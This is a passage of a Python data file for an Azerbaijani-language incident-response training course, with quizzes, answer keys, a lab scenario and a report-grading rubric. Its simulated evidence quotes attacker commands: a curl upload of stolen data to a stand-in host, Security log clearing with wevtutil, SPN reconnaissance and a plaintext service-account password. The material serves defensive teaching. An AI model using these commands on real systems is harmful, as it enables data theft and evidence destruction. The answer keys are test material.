        S("Ardıcıllıq və koordinasiya",
          "• Əvvəl müşahidə, sonra hərəkət: əhatəni bilmədən bir hostu təmizləmək hücumçunu xəbərdar edir.\n"
          "• Kredensial sıfırlamaları eyni anda: bir hesab sıfırlanıb, digəri qalsa, hücumçu ondan istifadə edir.\n"
          "• Servis hesabının söndürülməsi biznes prosesini (backup) dayandırır — sahibi ilə razılaşdırılır, amma W9 göstərdi ki, gecikmə baha başa gəlir.\n"
          "• Hər tədbirin sahibi və vaxtı: \"IT Ops, 11:00 UTC-yə qədər\".",
          "Bütün qapıların kilidini eyni gecə dəyişirsən, bir-bir yox."),
        S("Hesabat üçün yazı qaydası",
          "\"Recommended Actions\" bölməsində bir sətirdə bir konkret addım (rubrika ən azı 6 addım və hər biri 12+ simvol gözləyir):\n"
          "✔ \"svc_backup hesabını söndürmək və parolunu sıfırlamaq (gMSA-ya keçid)\"\n"
          "✔ \"cdn-update-sync.example, upload-cdn-sync.example, 198.51.100.23, 203.0.113.77 — firewall/proxy/DNS blok\"\n"
          "✘ \"Təhlükəsizliyi artırmaq\"\n"
          "✘ \"İstifadəçiləri öyrətmək\" (çox ümumi; \"maliyyə şöbəsi üçün phishing təlimi, makro siyasəti ilə birlikdə\" daha yaxşıdır)",
          "Təmir siyahısı: \"evi yaxşılaşdırmaq\" yox, \"mətbəxdə kranı dəyişmək\"."),
    ],
    [
        Q("q1", "Hansı tədbir containment-dir?",
          ["WS-FIN-07-nin reimage edilməsi", "C2 və exfil domen/IP-lərinin bloklanması", "Lessons learned görüşü", "Log ölçülərinin artırılması"], 1,
          "Containment hücumçunun hərəkətini dərhal məhdudlaşdırır."),
        Q("q2", "Niyə yalnız svc_backup-ın deyil, svc_sql və svc_report-un da parolu dəyişdirilməlidir?",
          ["Lazım deyil", "Hər üçü üçün RC4 biletləri alınıb (Kerberoasting): parollar oflayn sındırıla bilər", "Onlar admin-dir", "Qayda belədir"], 1,
          "Bilet hücumçunun əlindədir; zəif parol vaxt məsələsidir."),
        Q("q3", "Bu tövsiyənin problemi nədir?",
          ["Heç bir problemi yoxdur", "Çox ümumidir: konkret hesab, sistem, sahib və vaxt yoxdur", "Çox uzundur", "Texniki deyil"], 1,
          "Konkret, icra edilə bilən addımlar yazılmalıdır.",
          context="Recommended Actions:\n- Təhlükəsizliyi gücləndirmək"),
    ],
)

# ---------------------------------------------------------------- 9. Report writing

REPORT = L(
    "report-writing", "İnsident hesabatının yazılması",
    "Hesabat araşdırmanın nəticəsidir: onu rəhbərlik, IR komandası, auditorlar və bəlkə də hüquqşünaslar oxuyacaq. Platformadakı forma 10 bölmədən ibarətdir və rubrika hər bölmədə konkret faktları axtarır.",
    [
        S("10 bölmə və rubrika",
          "Bölmələr və çəkiləri (cəmi 100, keçid 70):",
          "Hər bölmə bir sualın cavabıdır; boş bölmə — cavabsız sual.",
          table=[["Bölmə", "Bal", "Rubrika nəyi yoxlayır"],
                 ["Incident Summary", "8", "Ən azı 120 simvol"],
                 ["Investigation Scope", "6", "Ən azı 60 simvol"],
                 ["Evidence Collected", "10", "Açar mənbələrin adları"],
                 ["Timeline of Events", "16", "Açar hadisələr və xronoloji ardıcıllıq"],
                 ["Indicators of Compromise", "16", "Açar IOC-lar; yalançı IOC-lara görə cərimə"],
                 ["MITRE ATT&CK Mapping", "12", "Gözlənilən texnikalar; uyğun olmayanlara cərimə"],
                 ["Severity Assessment", "8", "Düzgün səviyyə və əsaslandırma (40+ simvol)"],
                 ["Analyst Findings", "8", "Əsas tapıntılar"],
                 ["Recommended Actions", "8", "Konkret addımların sayı"],
                 ["Final Conclusion", "8", "Düzgün hökm, ziddiyyət olmadan"]]),
        S("Yazı tərzi",
          "• Fakt → mənbə: \"10:11:52 UTC msedgeupd.exe (curl.exe nüsxəsi) q4.bin-i upload-cdn-sync.example-ə göndərib (Security 4688, Sysmon 1/22/3)\".\n"
          "• Qısa cümlələr, passiv yox aktiv: \"implant tapşırıq yaratdı\".\n"
          "• Ehtimal dərəcəsi: \"təsdiqlənib\", \"ehtimal olunur\", \"məlum deyil\".\n"
          "• Ziddiyyətdən çəkinin: nəticədə həm \"true positive\", həm də \"false positive\" yazmayın.\n"
          "• Parol, token kimi həssas dəyərləri hesabatda tam yazmayın (\"svc_backup parolu command line-da açıq görünür\" kifayətdir).",
          "Polis protokolu: kim, nə, harada, nə vaxt, necə — və hər birinin sübutu."),
        S("Qaralama və təqdim etmə",
          "Forma qaralamanı saxlayır; təqdim etmədən əvvəl yoxlayın:\n"
          "□ Bütün vaxtlar UTC.\n"
          "□ Timeline-da ən azı 8–10 açar hadisə, ardıcıl.\n"
          "□ IOC-lar defang edilib, tipi göstərilib, qurban hostlar və qanuni fayllar yoxdur.\n"
          "□ MITRE ID-ləri formatda (T1059.001).\n"
          "□ Ən azı 6 konkret tədbir.\n"
          "□ Yekun hökm aydın: true positive, Critical.\n"
          "Rubrika təqdimatdan sonra hər bölmə üçün nəyin çatışmadığını göstərir; yenidən təqdim etmək olar. Model hesabat keçid balından sonra (və ya bir neçə cəhddən sonra) açılır.",
          "İmtahan kağızını verməzdən əvvəl hər sualı yenidən oxumaq.",
          note="Rubrika avtomatikdir: o, yazının keyfiyyətini yox, faktların və strukturun olmasını yoxlayır. Yaxşı hesabat rubrikadan çox şey verir.", kind="tip"),
    ],
    [
        Q("q1", "Ən çox bal hansı bölmələrdədir?", ["Summary və Scope", "Timeline və IOC (hər biri 16)", "Conclusion", "Severity"], 1,
          "Timeline və IOC-lar hesabatın əsas faktlarıdır."),
        Q("q2", "IOC bölməsində 10.20.10.40 yazmaq niyə bal itirir?",
          ["Format səhvdir", "SRV-FS-01 daxili qurban hostdur, IOC deyil", "IP-lər qəbul olunmur", "Bal itirmir"], 1,
          "Rubrika yalançı IOC-lara görə cərimə edir."),
        Q("q3", "Bu nəticənin problemi nədir?",
          ["Problem yoxdur", "Ziddiyyət: həm true positive, həm false positive", "Çox qısadır", "Severity yoxdur"], 1,
          "Rubrika ziddiyyətli ifadələri yarım balla qiymətləndirir.",
          context="Final Conclusion:\nTrue positive. Bəlkə də false positive, çünki bəzi hadisələr qanunidir."),
    ],
)

LESSONS = (OVERVIEW, TRIAGE, TIMELINE, PIVOTS, SCOPING, IOCS, SEVERITY, RESPONSE, REPORT)

# ---------------------------------------------------------------- Lab on the whole WS-FIN-07

LAB = (
    T("l1", "events", "Hansı Office prosesi ilk zərərli PowerShell-i (08:51:02 UTC) işə salıb? (prosesin adı)",
      "WINWORD.EXE (PID 6688): 08:50:48-də Invoice_2026_11.docm ilə açılıb, 08:51:02-də powershell.exe -NoP -W Hidden -EncodedCommand (PID 7996) onun uşağıdır — makro (T1566.001 → T1059.001).",
      accept=("WINWORD.EXE", "WINWORD", "Word"), hint="Security 4688 və ya Sysmon 1, 08:51 UTC; Creator/Parent Process Name.", level="beginner"),
    T("l2", "events", "PowerShell hansı faylı yaradıb (implant)? (fayl adı)",
      "upd_sync.exe: Sysmon 11 08:51:09, C:\\Users\\a.karimova\\AppData\\Roaming\\UpdSync\\upd_sync.exe, yaradan powershell.exe 7996; 4104-də yükləmə skripti.",
      accept=("upd_sync.exe", corp.PAYLOAD["path"]), hint="Sysmon 11 (FileCreate) 08:51 UTC.", level="beginner"),
    T("l3", "events", "İmplant hansı domenlə əlaqə saxlayır (C2)? (domen)",
      f"{corp.C2_DOMAIN} ({corp.C2_IP}): Sysmon 22 08:51:05 və 10:07:05, Sysmon 3 hər 60 s 443 portuna 08:55–10:38.",
      accept=(corp.C2_DOMAIN,), hint="Sysmon 22 (DNS query).", level="beginner"),
    T("l4", "events", "İmplantın (upd_sync.exe) Process ID-si nədir? (decimal)",
      "5212 (0x145C): Sysmon 1 08:54:58; Security 4688-lərdə Creator Process ID 0x145C — bütün sonrakı zərərli proseslərin anası.",
      accept=("5212", "0x145C", "0x145c"), hint="Sysmon 1 upd_sync.exe və ya 4688 Creator Process ID.", level="intermediate"),
    T("l5", "events", "Məlumatlar hansı IP ünvanına göndərilib?",
      f"{corp.EXFIL_IP} ({corp.EXFIL_DOMAIN}): 10:11:52 msedgeupd.exe (curl nüsxəsi) -T q4.bin; Sysmon 22 və 3 (443).",
      accept=(corp.EXFIL_IP,), hint="Sysmon 3, msedgeupd.exe.", level="intermediate"),
    T("l6", "events", "10:19:05 UTC-də implant nə etməyə çalışıb və nəticə nə olub?",
      "Security logunu təmizləməyə: cmd.exe /c wevtutil cl Security (ana upd_sync.exe). a.karimova admin deyil: wevtutil.exe və cmd.exe Exit Status 0x5 (access denied), 1102 yoxdur — WS-FIN-07-nin logları toxunulmazdır.",
      options=("Security logunu təmizləməyə çalışıb, 0x5 (access denied) ilə uğursuz olub", "Security logunu təmizləyib (1102)",
               "Defender-i söndürüb", "Yeni istifadəçi yaradıb"),
      correct=0, level="intermediate"),
    T("l7", "events", "10:21:54 UTC-də açılan remoting sessiyası hansı hesabın kredensialları ilə açılıb? (hesab)",
      "svc_backup: 4104 (PID 8640) — ConvertTo-SecureString 'Backup@2019', PSCredential('CDSLAB\\svc_backup'), New-PSSession -ComputerName SRV-FS-01; 4103 New-PSSession; WinRM 6; Sysmon 3 → 10.20.10.40:5985.",
      accept=("svc_backup", "CDSLAB\\svc_backup"), hint="PowerShell/Operational 4104, 10:21 UTC.", level="intermediate"),
    T("l8", "events", "SRV-FS-01-də silinən logların əvəzinə hücumçunun serverdə icra etdiyi əmrləri WS-FIN-07-də hansı PowerShell prosesinin (PID) logları göstərir?",
      "8640: powershell.exe -NoP -NonI -W Hidden -Command - (ana upd_sync.exe 5212). Onun 4104/4103-ləri Invoke-Command -Session $s ilə göndərilən bütün blokları saxlayır: Set-MpPreference, Remove-Item fin_q4.zip, wevtutil cl, auditpol.",
      accept=("8640", "0x21C0", "0x21c0"), hint="", level="advanced"),
    T("l9", "events", "Host təcrid olunanda (10:38 UTC) hansı persistence mexanizmləri aktiv idi?",
      "\\UpdSyncTask (4698 08:53 logon trigger, 10:16:44 4702 ilə hər 30 dəqiqəyə dəyişdirilib) və HKCU Run\\OneDriveUpdate (Sysmon 13 10:16:20, upd_sync.exe-nin nüsxəsi). sc create UpdSyncSvc 0x5 ilə uğursuz olub, 7045 yoxdur. Edge və Office xidmət/tapşırıqları qanunidir.",
      options=("\\UpdSyncTask (hər 30 dəq.) və HKCU Run\\OneDriveUpdate; xidmət yaradılmayıb",
               "UpdSyncSvc xidməti və \\UpdSyncTask", "Yalnız OneDrive Run dəyəri", "Heç biri: hamısı silinib"),
      correct=0, level="advanced"),
    T("l10", "events", "Bu hadisələrdən hansı hücumun hissəsi DEYİL?",
      "09:08 CcmExec.exe → powershell.exe -File HardwareInventory.ps1 (SYSTEM, 4104-də Get-CimInstance və Export-Clixml): SCCM inventarı. Qalanları implantın (5212) fəaliyyətidir.",
      options=("09:08 CcmExec → PowerShell HardwareInventory.ps1 (SYSTEM)", "09:35 cmd /c setspn -T cdslab.example -Q */*",
               "10:04 net use \\\\SRV-FS-01\\Backup$ /user:CDSLAB\\svc_backup", "10:06:58 powershell.exe -Version 2"),
      correct=0, level="advanced"),
)

# ---------------------------------------------------------------- SOC scenario

_HANDOVER = """IR handover, 18.11.2026 10:40 UTC
  WS-FIN-07 (10.20.30.47) EDR ilə təcrid olunub: 10:38
  Loglar toplanıb: WS-FIN-07 (bütün), SRV-FS-01, DC-01
  Açıq suallar: əhatə, hesablar, sızan məlumat, tədbirlər
  Tier 2 hesabatı 12:00 UTC-yə qədər gözləyir"""

_SIEM = """SIEM korrelyasiya (UTC):
08:42 EXCH-01  docm qoşması a.karimova + 3 alıcı (karantin: 3)
09:02 SRV-FS-01 4625 x13, 7 hesab, mənbə 10.20.30.47
09:12 DC-01    4771 x24 → 4740 s.huseynli, t.mammadov
09:20 lnx-app-02 sshd Accepted password deploy 10.20.30.47
09:36 DC-01    4769 RC4: svc_sql, svc_report, svc_backup
10:11 fw-edge  10.20.30.47 → 203.0.113.77:443  431 MB out
10:24 SRV-FS-01 1102, 4719 (W9)"""

_ACCOUNTS = """Hesablar:
a.karimova   istifadəçi, WS-FIN-07, phishing qurbanı
r.aliyev     09:06 SRV-FS-01 4624 (spraying-dən sonra)
svc_backup   SRV-FS-01 lokal admin, parol cmd-də açıq
s.huseynli   09:13 bloklandı (4740), uğurlu logon yoxdur
t.mammadov   09:14 bloklandı (4740), uğurlu logon yoxdur
svc_sql, svc_report  RC4 biletləri verilib (09:36)"""

SOC = Soc(
    title="WS-FIN-07: yekun araşdırma və cavab qərarları",
    brief="18.11.2026, 10:40 UTC. WS-FIN-07 təcrid olunub, loglar toplanıb. Siz araşdırmanı yekunlaşdırırsınız: hücumun başlanğıcı və sonu, "
          "ələ keçirilən hesablar, əhatə, sızan məlumat və tədbirlərin ardıcıllığı. Bu qərarlar insident hesabatının əsasıdır.",
    evidence=(("IR handover", _HANDOVER), ("SIEM korrelyasiya", _SIEM), ("Hesablar", _ACCOUNTS)),
    tasks=(
        T("s1", "evidence", "İlkin girişin MITRE alt texnikasını yazın.",
          "T1566.001 Phishing: Spearphishing Attachment — Invoice_2026_11.docm, WINWORD → PowerShell.", accept=("T1566.001",)),
        T("s2", "evidence", "Məlumatların çıxarılmasının MITRE alt texnikasını yazın.",
          "T1048.002 Exfiltration Over Asymmetric Encrypted Non-C2 Protocol: curl (msedgeupd.exe) ilə HTTPS üzərindən C2-dən fərqli serverə.",
          accept=("T1048.002", "T1048")),
        T("s3", "evidence", "Hansı hesabların kredensialları sıfırlanmalı və ya hesablar söndürülməlidir?",
          "a.karimova (sessiya, phishing qurbanı), r.aliyev (spraying ilə parol), svc_backup (Kerberoasting, parol açıq görünüb) — dərhal; svc_sql və svc_report — RC4 biletləri hücumçudadır, parollar dəyişdirilməlidir. s.huseynli və t.mammadov yalnız bloklanıb: kilidi açmaq və parolu yoxlamaq kifayətdir.",
          options=("a.karimova, r.aliyev, svc_backup dərhal; svc_sql və svc_report parolları; s.huseynli/t.mammadov yalnız kilid açılması",
                   "Yalnız a.karimova", "Yalnız bloklanmış hesablar (s.huseynli, t.mammadov)", "Bütün domen istifadəçiləri, krbtgt daxil, dərhal"),
          correct=0),
        T("s4", "evidence", "Əhatəyə hansı sistemlər daxildir?",
          "WS-FIN-07 (implant), SRV-FS-01 (svc_backup ilə remoting, arxiv, log silinməsi), DC-01 (Kerberos hücumlarının hədəfi; uğurlu kompromis sübutu yoxdur, amma yoxlanmalı), lnx-app-02 (deploy SSH və cron — Linux komandası), EXCH-01 (digər 3 alıcı — karantində, yoxlanmalı).",
          options=("WS-FIN-07, SRV-FS-01, DC-01, lnx-app-02 və digər phishing alıcıları", "Yalnız WS-FIN-07",
                   "WS-FIN-07 və SRV-FS-01", "Bütün şəbəkə, heç bir prioritet olmadan"),
          correct=0),
        T("s5", "evidence", "Hansı ardıcıllıq düzgündür?",
          "Əvvəl containment (bloklar, hesablar, təcrid), sonra eradication (reimage, persistence silinməsi, servis parolları), sonra recovery (SRV-FS-01 audit/Defender, monitorinq) və lessons learned. Hesab sıfırlamaları koordinasiyalı, eyni vaxtda.",
          options=("Containment → eradication → recovery → lessons learned; kredensial sıfırlamaları eyni anda",
                   "Əvvəl WS-FIN-07-ni reimage etmək, sonra araşdırmaq", "Əvvəl lessons learned görüşü",
                   "Yalnız GPO-nun SRV-FS-01-i bərpa etməsini gözləmək"),
          correct=0),
        T("s6", "evidence", "Sızan məlumat haqqında hesabatda nə yazılmalıdır?",
          "SRV-FS-01 D:\\Shares\\Finance-dən *.xlsx, *.pdf (Q4), fin_q4.zip, ~431 MB, 10:11:52–10:14:47 UTC, upload-cdn-sync.example (203.0.113.77). Məzmunun dəqiq siyahısı üçün backup/VSS-dən arxivin bərpası; DPO və hüquq şöbəsinə bildiriş — hüquqi qiymətləndirmə onlarındır.",
          options=("Mənbə, növ, həcm, vaxt və təyinat; dəqiq siyahı üçün bərpa; DPO/hüquq şöbəsinə bildiriş",
                   "Sızma olmayıb, çünki fin_q4.zip silinib", "Yalnız \"məlumat sızıb\"", "GDPR pozuntusu təsdiqlənib, cərimə gözlənilir"),
          correct=0),
        T("s7", "evidence", "Yekun hökm və severity hansıdır?",
          "True positive, Critical: icra olunmuş implant, üç ələ keçirilmiş hesab (biri server admini), lateral movement, məlumat sızması, müdafiənin söndürülməsi və log silinməsi, aktiv persistence.",
          options=("True positive, Critical", "True positive, Medium", "False positive", "Benign: IT fəaliyyəti"),
          correct=0),
    ),
    conclusion="Tier 2 üçün 5–8 cümləlik yekun xülasə yazın: hücum zənciri (UTC), hesablar, əhatə, sızan məlumat, hökm və prioritet tədbirlər. Sonra tam hesabatı \"Report\" bölməsində doldurun.",
    model_answer="08:50–08:51 UTC a.karimova Invoice_2026_11.docm-u açdı; makro PowerShell ilə upd_sync.exe-ni yüklədi, \\UpdSyncTask yaradıldı və implant 08:55-dən cdn-update-sync.example (198.51.100.23) ilə beacon etdi.\n"
                 "09:01–09:36 kəşfiyyat, SRV-FS-01-ə spraying (r.aliyev), DC-01-ə Kerberos brute force və Kerberoasting (svc_backup parolu sındırıldı).\n"
                 "10:04–10:07 svc_backup ilə SRV-FS-01-də Finance fayllarını arxivlədi; 10:10–10:14 q4.bin-i adı dəyişdirilmiş curl ilə upload-cdn-sync.example-ə (203.0.113.77, ~431 MB) göndərdi.\n"
                 "10:16 Run\\OneDriveUpdate və 30 dəqiqəlik tapşırıq; 10:19 WS-FIN-07-də log təmizləmə uğursuz (0x5); 10:21–10:26 SRV-FS-01-də Defender söndürüldü, arxiv silindi, loglar təmizləndi, audit söndürüldü.\n"
                 "Hökm: true positive, Critical. Tədbirlər: bloklar, a.karimova/r.aliyev/svc_backup, servis parolları, reimage, SRV-FS-01 bərpası, əhatə üzrə hunting, DPO/hüquq bildirişi.",
    key_points=(
        "İlkin giriş (T1566.001) və icra (WINWORD → PowerShell) göstərilib.",
        "Ələ keçirilən hesablar (a.karimova, r.aliyev, svc_backup) və yalnız bloklananlar ayrılıb.",
        "Exfiltration: həcm, vaxt, təyinat (203.0.113.77) qeyd olunub.",
        "Persistence (tapşırıq, Run) və log silinməsi (SRV-FS-01) daxildir.",
        "Hökm: true positive, Critical.",
        "Containment → eradication → recovery ardıcıllığı və koordinasiyalı kredensial sıfırlaması.",
    ),
    level="advanced",
    solution=(
        ("Yanaşma", "Alertdən (msedgeupd → 203.0.113.77) geriyə PID 8376 → 5212 → 7996 → WINWORD ilə ilkin girişə, irəliyə isə 5212-nin bütün uşaqları ilə sona qədər. "
                    "Sonra əhatə: hesablar, hostlar, xarici IOC-lar; hər faktın mənbəyi."),
        ("Sübutların oxunması", "• 4688/Sysmon 1: WINWORD → powershell -EncodedCommand → (4104) yükləmə → Sysmon 11 upd_sync.exe.\n"
                                "• 4698 \\UpdSyncTask, Sysmon 3 beacon 60 s.\n"
                                "• 4688 net/nltest/setspn; net use svc_backup.\n"
                                "• 4104 r.ps1 (Compress-Archive), WinRM 6.\n"
                                "• Sysmon 1/11/22/3/26: q4.bin, msedgeupd=curl, upload, del.\n"
                                "• Sysmon 13, 4702, sc.exe 0x5.\n"
                                "• wevtutil 0x5; 4104 PID 8640 → SRV-FS-01 əmrləri."),
        ("Tapıntılar", "1. Phishing ilə ilkin giriş və implant.\n2. Kəşfiyyat və kredensial hücumları (spraying, Kerberoasting).\n3. svc_backup ilə lateral movement və toplama.\n"
                       "4. ~431 MB maliyyə məlumatının sızması.\n5. Persistence: tapşırıq və Run.\n6. İzlərin silinməsi: WS-FIN-07-də uğursuz, SRV-FS-01-də uğurlu."),
        ("Tez-tez edilən səhvlər", "• SCCM, Defender, Edge, Office, OneDrive hadisələrini zərərli saymaq.\n"
                                   "• s.huseynli/t.mammadov-u \"ələ keçirilmiş\" adlandırmaq.\n"
                                   "• fin_q4.zip silindiyi üçün \"sızma yoxdur\" demək.\n"
                                   "• T1543.003-ü uğurlu texnika kimi yazmaq.\n"
                                   "• Hesabatda Bakı vaxtını UTC kimi yazmaq."),
        ("Alternativ izahlar", "• IT skripti: tiket yoxdur, Office makrosundan başlayan zəncir, gizli PowerShell, xarici domenlər.\n"
                               "• Qanuni backup işi: svc_backup interaktiv/remoting ilə işləmir, Defender və audit söndürülmür, arxiv xarici serverə göndərilmir."),
        ("Tövsiyə olunan nəticə", "True positive, Critical. Containment (bloklar, hesablar, təcrid) → eradication (reimage, servis parolları, persistence) → recovery (SRV-FS-01) → lessons learned. "
                                  "Növbəti addım: 10 bölməlik insident hesabatı."),
    ),
)

# ---------------------------------------------------------------- Incident report rubric (graded on the server)

REPORT_SPEC = ReportSpec(
    sources=("Security", "Sysmon", "PowerShell", "SRV-FS-01", "DC-01"),
    timeline=(
        ("08:51 phishing makrosu: WINWORD → PowerShell", ("08:51",)),
        ("08:53 \\UpdSyncTask scheduled task", ("08:53",)),
        ("09:01 domen kəşfiyyatı", ("09:01", "09:02")),
        ("09:36 Kerberoasting", ("09:35", "09:36")),
        ("10:04 net use svc_backup / 10:07 arxivləmə", ("10:04", "10:07")),
        ("10:11 exfiltration", ("10:10", "10:11", "10:12")),
        ("10:16 persistence (Run, 4702)", ("10:16",)),
        ("10:24 SRV-FS-01 log silinməsi", ("10:21", "10:22", "10:24")),
    ),
    iocs=(
        ("C2 domeni", (corp.C2_DOMAIN,)),
        ("C2 IP", (corp.C2_IP,)),
        ("Exfiltration domeni", (corp.EXFIL_DOMAIN,)),
        ("Exfiltration IP", (corp.EXFIL_IP,)),
        ("upd_sync.exe (ad və ya SHA-256)", ("upd_sync.exe", corp.PAYLOAD["sha256"])),
        ("Scheduled task", ("UpdSyncTask",)),
        ("Run dəyəri / OneDriveUpdate.exe", ("OneDriveUpdate",)),
        ("Phishing göndərən və ya qoşma", ("cdslab-payroll.example", "Invoice_2026_11.docm")),
    ),
    mitre=("T1566.001", "T1059.001", "T1053.005", "T1071.001", "T1558.003", "T1021.006", "T1048.002", "T1547.001", "T1070.001"),
    severity=("critical",),
    findings=(
        ("Phishing ilə ilkin giriş", ("phishing", "docm", "winword", "makro")),
        ("Kredensial hücumları / svc_backup", ("kerberoast", "svc_backup", "spray")),
        ("Məlumat sızması", ("exfil", "sızma", "sızıb", "upload-cdn-sync", corp.EXFIL_IP)),
        ("Persistence", ("persistence", "updsynctask", "onedriveupdate", "run")),
        ("İzlərin silinməsi", ("1102", "wevtutil", "təmizlən", "log silin")),
    ),
    verdict=("true positive",),
    model=(
        ("summary", "18.11.2026 08:50 UTC-də a.karimova phishing qoşmasını (Invoice_2026_11.docm) açdı; makro PowerShell ilə upd_sync.exe implantını yüklədi. "
                    "Hücumçu kəşfiyyat və kredensial hücumları ilə svc_backup servis hesabının parolunu əldə edib SRV-FS-01-dən Finance Q4 sənədlərini (~431 MB) "
                    "upload-cdn-sync.example-ə çıxardı, persistence qurdu və fayl serverində izləri sildi. True positive, Critical."),
        ("scope", "Hostlar: WS-FIN-07 (bütün loglar), SRV-FS-01, DC-01; əlavə: lnx-app-02 (Linux komandası), EXCH-01 (digər alıcılar). Zaman: 08:30–10:40 UTC. "
                  "Məhdudiyyət: SRV-FS-01 Security 10:24-də təmizlənib — əvvəlki hadisələr SIEM-dən."),
        ("evidence", "WS-FIN-07: Security (4688/4689, 4698/4702), Sysmon (1, 3, 11, 13, 22, 26), PowerShell/Operational (4104/4103), Windows PowerShell (400/403), WinRM 6, System. "
                     "SRV-FS-01: Security (4625/4624/5140, 1102, 4719), System 104, PowerShell/Operational, Defender. DC-01: 4768/4769/4771/4740. SIEM: firewall, proxy, mail gateway."),
        ("timeline", "08:50 UTC — WINWORD Invoice_2026_11.docm açır\n08:51 UTC — powershell -EncodedCommand, upd_sync.exe yüklənir (T1059.001, T1105)\n"
                     "08:53 UTC — \\UpdSyncTask (4698, T1053.005)\n08:55 UTC — beacon 198.51.100.23:443 hər 60 s (T1071.001)\n09:01 UTC — whoami, net user/group, nltest (T1087.002)\n"
                     "09:02 UTC — SRV-FS-01-ə spraying, 09:06 r.aliyev logon (T1110.003)\n09:12 UTC — DC-01 Kerberos brute force, 2 lockout\n09:36 UTC — Kerberoasting (T1558.003)\n"
                     "10:04 UTC — net use Backup$ svc_backup (T1021.002)\n10:07 UTC — r.ps1, WinRM, Compress-Archive fin_q4.zip (T1021.006, T1560.001)\n"
                     "10:11 UTC — msedgeupd.exe (curl) q4.bin → upload-cdn-sync.example (T1036.003, T1048.002)\n10:16 UTC — Run\\OneDriveUpdate, \\UpdSyncTask hər 30 dəq. (T1547.001)\n"
                     "10:19 UTC — wevtutil cl Security, 0x5\n10:21–10:24 UTC — SRV-FS-01: Defender off, fin_q4.zip silinir, 1102/104, 4719 (T1562.001, T1070.001, T1562.002)\n10:38 UTC — WS-FIN-07 təcrid"),
        ("iocs", "domain  cdn-update-sync[.]example\nip  198.51.100[.]23\ndomain  upload-cdn-sync[.]example\nip  203.0.113[.]77\n"
                 f"sha256  {corp.PAYLOAD['sha256']}  upd_sync.exe\nfile  %APPDATA%\\UpdSync\\upd_sync.exe, %LOCALAPPDATA%\\Microsoft\\OneDrive\\Update\\OneDriveUpdate.exe\n"
                 "task  \\UpdSyncTask\nreg  HKCU\\...\\Run\\OneDriveUpdate\nemail  payroll@cdslab-payroll[.]example, Invoice_2026_11.docm"),
        ("mitre", "T1566.001, T1059.001, T1105, T1053.005, T1071.001, T1087.002, T1110.003, T1558.003, T1021.002, T1021.006, T1560.001, T1036.003, T1048.002, "
                  "T1547.001, T1562.010, T1562.001, T1070.001, T1070.004, T1562.002"),
        ("severity", "Critical: maliyyə məlumatı sızıb, server admini olan servis hesabı ələ keçirilib, lateral movement, müdafiə söndürülüb və loglar silinib, persistence aktiv."),
        ("findings", "Phishing → implant → kəşfiyyat → spraying və Kerberoasting → svc_backup ilə SRV-FS-01 → arxiv → exfiltration → persistence → izlərin silinməsi. "
                     "WS-FIN-07-də log silinməsi uğursuz, SRV-FS-01-də uğurlu; əmrlər WS-FIN-07 PowerShell loglarında qalıb."),
        ("actions", "C2/exfil domen və IP-lərini bloklamaq\nsvc_backup və r.aliyev-i söndürmək, parolları sıfırlamaq\na.karimova sessiyalarını bitirmək və parolu sıfırlamaq\n"
                    "svc_sql, svc_report parollarını dəyişmək, AES-only, gMSA\nWS-FIN-07-ni reimage etmək\nSRV-FS-01: Defender, Tamper Protection, audit, persistence yoxlaması\n"
                    "Mühit üzrə IOC hunting, digər 3 alıcının yoxlanması\nDPO və hüquq şöbəsinə bildiriş\nMakro bloklanması, PowerShell 2.0-ın silinməsi, serverlərdə Sysmon"),
        ("conclusion", "True positive, Critical: məqsədyönlü hücum maliyyə məlumatlarının sızması ilə nəticələnib."),
    ),
    ioc_decoys=(
        ("10.20.10.40", "SRV-FS-01 — daxili qurban serverdir, IOC deyil"),
        ("MicrosoftEdgeUpdate.exe", "qanuni Edge updater xidməti (7045, SYSTEM, Program Files)"),
        ("HardwareInventory.ps1", "SCCM inventar skriptidir (CcmExec, SYSTEM)"),
        ("OneDrive.exe", "qanuni OneDrive-ın öz Run dəyəri (/background)"),
    ),
    mitre_wrong=("T1486", "T1190", "T1003.001", "T1543.003"),
    verdict_wrong=("false positive", "benign"),
    min_actions=6,
)

# ---------------------------------------------------------------- Real-tool tasks

EXT = (
    X("x1", "PowerShell", "Öz kompüterinizin hadisələrindən zaman xətti qurun",
      ("PowerShell \"Run as administrator\" (Security üçün). Yalnız oxuyur; nəticə CSV faylıdır.",),
      (("cmd", "$since = (Get-Date).AddHours(-24)"),
       ("cmd", "$ev = @(Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624,4634,4672,4688; StartTime=$since} -ErrorAction SilentlyContinue) + "
               "@(Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045,7036,6005,6006; StartTime=$since} -ErrorAction SilentlyContinue)"),
       ("cmd", "$ev | Sort-Object TimeCreated | Select-Object @{n='UTC';e={$_.TimeCreated.ToUniversalTime().ToString('yyyy-MM-dd HH:mm:ss')}}, LogName, Id, "
               "@{n='Msg';e={($_.Message -split \"`n\")[0]}} | Export-Csv $env:USERPROFILE\\Desktop\\timeline.csv -NoTypeInformation"),
       ("look", "CSV-ni açın: kompüterin açılması, sizin logon-unuz, işə düşən proqramlar və xidmətlər ardıcıllıqla görünürmü?")),
      "Son 24 saatın UTC zaman xətti (CSV).",
      ("CSV yaradıldı", "Vaxtlar UTC-dədir", "Öz logon-umu və kompüterin açılmasını tapdım"),
      "Faylı paylaşmayın: hesab adları və proqramlar şəxsi məlumatdır."),
    X("x2", "Timeline Explorer", "Eric Zimmerman alətləri ilə .evtx-i cədvəldə açın",
      ("EvtxECmd və Timeline Explorer (ericzimmerman.github.io, pulsuz). Öz kompüterinizin logu ilə işləyin.",),
      (("cmd", "wevtutil epl Security C:\\Temp\\Security.evtx"),
       ("cmd", "EvtxECmd.exe -f C:\\Temp\\Security.evtx --csv C:\\Temp\\out"),
       ("do", "Timeline Explorer-də CSV-ni açın, Event Id sütununu 4688 ilə filtrləyin, Executable Info sütununa baxın."),
       ("look", "Simulyatorda olduğu kimi PID, ana proses və command line ilə pivot edə bilirsinizmi?")),
      "Security logu cədvəl şəklində, filtr və qruplaşdırma ilə.",
      ("Log ixrac olundu", "CSV Timeline Explorer-də açıldı", "4688 filtri tətbiq olundu"), required=False),
    X("x3", "Hesabat", "Öz araşdırmanız üçün qısa hesabat şablonu",
      ("Mətn redaktoru. Real məlumat yox, x1-in nəticəsi və ya uydurma \"təlim insidenti\".",),
      (("do", "10 bölməni (Summary … Conclusion) başlıq kimi yazın."),
       ("do", "x1-dəki CSV-dən 5 sətirlik timeline çıxarın (UTC)."),
       ("look", "Hansı bölmələri doldurmaq üçün məlumatınız çatmır? Bu, sizin logging baseline-ınızın boşluğudur.")),
